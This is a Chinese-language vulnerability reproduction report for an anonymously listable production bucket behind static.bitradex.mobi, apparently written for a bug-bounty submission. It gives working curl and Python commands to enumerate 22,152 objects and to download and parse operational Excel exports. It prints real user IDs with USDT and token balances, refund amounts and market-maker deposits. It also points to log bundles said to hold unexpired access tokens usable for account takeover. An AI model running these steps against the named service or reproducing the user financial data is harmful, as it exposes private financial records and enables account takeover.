# 生产对象桶 noahex-prod-public 匿名列桶 + 匿名下载运营资金导出（自定义域 static.bitradex.mobi）

## 前置条件
- 目标存在生产对象桶 `noahex-prod-public`，并绑定自定义域 `static.bitradex.mobi`（CNAME → `static.bitradex.mobi.cdn.cloudflare.net`，Cloudflare R2 / S3 兼容接口）。
- 桶策略/ACL 未限制匿名主体的 `s3:ListBucket` 与 `s3:GetObject`：`?list-type=2`（ListObjectsV2）无需 AK/SK/签名/Cookie 即返回 200 XML。
- 无需任何登录态；纯只读 GET/HEAD 即可完整复现。
- 执行机禁用本地代理：`curl.exe --noproxy "*"`（python 用 `trust_env=False`，否则回包可能被代理改写）。

## 面 A：自定义域（推荐，直接命中 CDN 前置的 R2/S3 兼容面）
```bash
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36"

# ① 列桶，第一页 1000 条
curl --noproxy '*' -sS -A "$UA" \
  "https://static.bitradex.mobi/?list-type=2&max-keys=1000" -o page1.xml
# 判据：HTTP 200，Content-Type: application/xml，
#   <ListBucketResult><Name>noahex-prod-public</Name><KeyCount>1000</KeyCount>
#   <IsTruncated>true</IsTruncated><NextContinuationToken>...</NextContinuationToken>
```

## 面 B：AWS S3 原生端点（同桶，交叉确认）
```bash
curl --noproxy '*' -sS "https://noahex-prod-public.s3.<region>.amazonaws.com/?list-type=2&max-keys=1000"
# path-style 备选：
curl --noproxy '*' -sS "https://s3.<region>.amazonaws.com/noahex-prod-public?list-type=2"
# 账号级：
curl --noproxy '*' -sS "https://s3.<region>.amazonaws.com/"
```

## 翻页（关键坑位）
`<NextContinuationToken>` 必须**整段 URL 编码**后再传入，`/` 必须编码成 `%2F`，否则返回 `InvalidArgument`：
```bash
TOKEN=$(python -c "import re,urllib.parse,sys;print(urllib.parse.quote(re.search(r'<NextContinuationToken>(.*?)</NextContinuationToken>',open('page1.xml',encoding='utf-8').read()).group(1),safe=''))")
curl --noproxy '*' -sS "https://static.bitradex.mobi/?list-type=2&max-keys=1000&continuation-token=$TOKEN" -o page2.xml
```
本次实测 23 页：前 22 页各 `KeyCount=1000`，末页 `KeyCount=152`、`IsTruncated=false`，累计 **22,152 个 key**（落 `keys.tsv`，含 size / last_modified）。

## 匿名对象读取与资金明细还原
```bash
curl --noproxy '*' -sS -o a.xlsx "https://static.bitradex.mobi/excel/spot_userFund-1737630535028.xlsx"
# 200 + Content-Length 即匿名可读
python - <<'PY'
import zipfile, re
z = zipfile.ZipFile('a.xlsx')
ss = re.findall(r'<t[^>]*>(.*?)</t>', z.read('xl/sharedStrings.xml').decode('utf-8'), re.S)
sheet = z.read('xl/worksheets/sheet1.xml').decode('utf-8')
print(ss[:20]); print(sheet[:500])
PY
```
解析结果示例（用户ID | 币种 | 数量）：
```
55169050151 | usdt | 999.90000001
55160835101 | usdt | 1000
55198529547 | usdt | 124
```

## 实测公开的运营导出（44 份 excel/）
| 对象 | 规模 | 敏感内容示例 |
|---|---|---|
| `excel/spot_userFund-1737630535028.xlsx` | 9,685B | 用户ID+币种+余额，如 `55169050151/ usdt /999.90000001` |
| `excel/maker_userFund(1)-1743590031728.xlsx` | 10,787B | 做市/量化充值：`58309284577/ usdt /20000000/ 平台币量化充值`、`58309284577/ btx /100000000` |
| `excel/节点退款-1746082765014.xlsx` | 15,676B | 285 行用户ID+退款金额，如 `56703515787/ usdt /1666.67/ 节点退款` |
| `excel/现货第一批 划转账户-1739077868726.xlsx` | 12,687B | 97 行，如 `55875719841/ sui /1000000` |
| `excel/增金20万-1746200573032.xlsx` | 11,312B | 181 行 × 200000 USDT，含运营备注「晒单做教程专用」 |

另有 719 个 Java 序列化 ML 模型（风控/量化）与 App 静态资源同桶公开。

## 判定与边界
- **成立**：匿名 `?list-type=2` 返回 200 + `<ListBucketResult><Name>noahex-prod-public</Name>`；任意 `excel/*.xlsx` 匿名 GET 返回 200 且可解析出用户ID/金额。
- **证伪**：403 AccessDenied（策略已收紧/已修复）、404 NoSuchBucket（区域/端点错或桶名错，换区域再判）。
- **假阳性排除**：200 但正文是 SPA 首页 HTML、无 `<ListBucketResult>` ⇒ 静态托管回落，不算可列。
- **本桶定性边界**：`backend/`、`jar/`、`web/`、`_next/`、`config/` 前缀均 0 对象；`.jar/.war/.yaml/.yml/.properties/.env/.json/.map/.pem` 全量计数为 0 ⇒ **本桶不含网关 JWT secret**，不要按密钥泄露申报（与 noahex-dev 桶的 fat JAR 泄密型不同）。按业务数据（PII + 资金明细）公开定性。
- 离线 POC 报告另称该账号桶内 11,795 个用户日志包可解析未过期 RS256 accessToken（账户接管链），此为离线报告结论，本次在线未下载日志、未提取 token，仅作线索保留。